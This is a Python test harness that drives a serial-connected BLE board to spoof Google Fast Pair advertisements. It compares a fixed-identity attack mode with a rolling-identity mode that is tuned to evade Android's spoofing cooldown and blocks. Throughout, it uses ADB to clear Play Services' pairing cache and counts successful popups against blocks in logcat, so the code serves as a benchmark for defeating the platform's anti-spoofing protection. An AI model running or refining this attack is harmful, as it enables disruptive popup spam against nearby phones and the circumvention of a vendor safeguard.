#!/usr/bin/env python3
"""Head-to-head real-world test: fixed-cast Fast Pair stealth (0x07) vs rolling-identity (0x09).

Same cast size + dwell for both. Long window, bucketed per 30s so the fixed cast's plateau
(per-model cooldown ceiling) vs the rolling cast's sustained rate is visible. Uses the proven
methodology: force-stop GMS to clear the FastPairCache, wait for the Nearby scanner to resume,
then count "should trigger a half sheet" (real popup) vs "spoofing" (block) from logcat.

Usage: python -I roll_vs_fixed.py [cast=3] [dwell=4] [iv=20] [cooldown=45] [window=150]
"""
import sys, time, subprocess, serial

PORT = "COM22"
ADB = r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"

cast     = int(sys.argv[1]) if len(sys.argv) > 1 else 3
dwell    = int(sys.argv[2]) if len(sys.argv) > 2 else 4
iv       = int(sys.argv[3]) if len(sys.argv) > 3 else 20
cooldown = int(sys.argv[4]) if len(sys.argv) > 4 else 45
window   = int(sys.argv[5]) if len(sys.argv) > 5 else 150

def frame(p):
    b = bytes([0xAA, 0x01, 0x00, 0x00, 0x01, len(p) & 0xFF, (len(p) >> 8) & 0xFF]) + p
    x = 0
    for z in b:
        x ^= z
    return b + bytes([x])

def scanner_ready():
    subprocess.run([ADB, "shell", "am", "force-stop", "com.google.android.gms"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "svc", "power", "stayon", "usb"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "input", "keyevent", "KEYCODE_WAKEUP"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "wm", "dismiss-keyguard"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    subprocess.run([ADB, "logcat", "-c"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    for _ in range(30):
        out = subprocess.run([ADB, "logcat", "-d"], capture_output=True, text=True,
                             errors="replace").stdout
        if "NearbyDiscovery" in out:
            return True
        time.sleep(2)
    return False

def run(attack, label):
    print(f"\n########## {label}  (attack=0x{attack:02X}, cast={cast}, dwell={dwell}s, "
          f"iv={iv}ms, cooldown={cooldown}s) ##########")
    print("  clearing FastPairCache + waiting for Nearby scanner...")
    ready = scanner_ready()
    print(f"  scanner_ready={ready}")

    # Open serial (resets the board), wait for boot, tune, start. 5th byte cooldownSec is new
    # (0x09 only; harmless to 0x07). macHold doubles as cast size for both stealth modes.
    s = serial.Serial(PORT, 115200, timeout=0.2); time.sleep(3.5); s.reset_input_buffer()
    s.write(frame(bytes([0x7A, iv & 0xFF, cast & 0xFF, 0, dwell & 0xFF, cooldown & 0xFF]))); s.flush(); time.sleep(0.3)
    s.write(frame(bytes([0x77, attack & 0xFF]))); s.flush(); time.sleep(0.4)
    s.reset_input_buffer(); s.write(frame(bytes([0x79]))); s.flush(); time.sleep(0.35)
    r = s.read(256); i = r.find(0xDB)
    st = (r[i+1], r[i+2], int.from_bytes(r[i+3:i+7], "little")) if i >= 0 and len(r)-i >= 7 else None
    print(f"  firmware status (run,attack,pkts)={st}")
    s.close()  # leave attack running

    subprocess.run([ADB, "logcat", "-c"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    nb = max(1, window // 30)
    buckets_pop = [0]*(nb+1); buckets_blk = [0]*(nb+1)
    pops = blks = 0; models = set()
    p = subprocess.Popen([ADB, "logcat", "-v", "brief"], stdout=subprocess.PIPE, text=True, errors="replace")
    t0 = time.time()
    try:
        while time.time() - t0 < window:
            line = p.stdout.readline()
            if not line:
                continue
            low = line.lower()
            if "fastpair" not in low and "nearby" not in low and "halfsheet" not in low:
                continue
            b = int((time.time() - t0) // 30)
            if "should trigger a half sheet" in low:
                pops += 1; buckets_pop[b] += 1
            elif "spoofing" in low or "blocking" in low:
                blks += 1; buckets_blk[b] += 1
    finally:
        p.terminate()

    # stop the attack (fresh serial = board reset, fine)
    s = serial.Serial(PORT, 115200, timeout=0.2); time.sleep(3.5)
    s.write(frame(bytes([0x78]))); s.flush(); time.sleep(0.3); s.close()

    rate = pops * 60.0 / window
    print(f"  --- {label} RESULT over {window}s ---")
    print(f"      popups (half-sheet triggers): {pops}   -> {rate:.1f}/min")
    print(f"      spoofing blocks            : {blks}")
    print(f"      per-30s popups : {buckets_pop[:nb]}")
    print(f"      per-30s blocks : {buckets_blk[:nb]}")
    return pops, blks, rate, buckets_pop[:nb]

print("=== Fast Pair: fixed-cast (0x07) vs rolling-identity (0x09) ===")
f_pop, f_blk, f_rate, f_buk = run(0x07, "FIXED CAST  0x07")
r_pop, r_blk, r_rate, r_buk = run(0x09, "ROLLING     0x09")

print("\n==================== SUMMARY ====================")
print(f"  FIXED  0x07 : {f_pop} popups ({f_rate:.1f}/min), {f_blk} blocks   buckets={f_buk}")
print(f"  ROLL   0x09 : {r_pop} popups ({r_rate:.1f}/min), {r_blk} blocks   buckets={r_buk}")
if r_rate > f_rate and r_blk <= max(2, f_blk):
    print(f"  -> ROLLING SUSTAINS: {r_rate:.1f}/min vs fixed {f_rate:.1f}/min, "
          f"blocks {r_blk} vs {f_blk}. Beats the fixed-cast ceiling.")
elif r_blk > max(2, f_blk):
    print(f"  -> rolling tripped more blocks ({r_blk}) — cast/cooldown needs tuning.")
else:
    print(f"  -> no clear win this run; check scanner_ready / screen / re-run.")
